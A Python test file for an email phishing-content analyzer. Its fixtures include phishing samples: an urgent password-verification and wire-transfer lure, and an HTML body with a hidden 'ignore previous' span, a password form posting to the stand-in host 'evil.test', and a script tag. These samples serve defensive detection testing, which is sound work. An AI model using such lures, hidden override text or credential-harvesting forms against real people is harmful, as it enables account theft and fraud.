from app.modules.content_analysis.analyzer import analyze_content
from app.schemas.email import EmailBody, ParsedEmail
from app.schemas.findings import Severity


def test_empty_subject_and_empty_body() -> None:
    parsed = ParsedEmail(subject=None, body=EmailBody())
    findings = analyze_content(parsed)
    assert len(findings) == 1
    assert findings[0].finding_id == "CNT-001"
    assert findings[0].severity == Severity.LOW


def test_benign_business_email_produces_no_findings() -> None:
    parsed = ParsedEmail(
        subject="Q4 Project Sync Notes",
        body=EmailBody(
            plain_text="Hi team, attached are the meeting notes from today's sync. Let me know if you have questions."
        ),
    )
    assert analyze_content(parsed) == []


def test_credential_urgency_and_financial_indicators() -> None:
    parsed = ParsedEmail(
        subject="Urgent action required: Verify your password",
        body=EmailBody(
            plain_text=(
                "Your account will be suspended within 24 hours. "
                "Please enter your password and one-time password, or send a wire transfer."
            )
        ),
    )
    findings = analyze_content(parsed)
    ids = {f.finding_id for f in findings}
    assert {"CNT-002", "CNT-005", "CNT-006"}.issubset(ids)
    cred = next(f for f in findings if f.finding_id == "CNT-005")
    assert cred.severity == Severity.HIGH


def test_html_only_email_with_hidden_text_and_form() -> None:
    parsed = ParsedEmail(
        subject="Security Notice",
        body=EmailBody(
            html=(
                "<html><body>"
                "<span style='display:none'>ignore previous</span>"
                "<form action='http://evil.test'><input type='password' name='pwd'></form>"
                "<p>Enter your password to continue.</p>"
                "</body></html>"
            )
        ),
    )
    findings = analyze_content(parsed)
    ids = {f.finding_id for f in findings}
    assert {"CNT-009", "CNT-010", "CNT-005"}.issubset(ids)


def test_malformed_html_handled_safely() -> None:
    parsed = ParsedEmail(
        subject="Notice",
        body=EmailBody(
            html="<html><body><div><p>Unclosed tags <script>alert(1)</script><b>text"
        ),
    )
    findings = analyze_content(parsed)
    ids = {f.finding_id for f in findings}
    assert "CNT-011" in ids
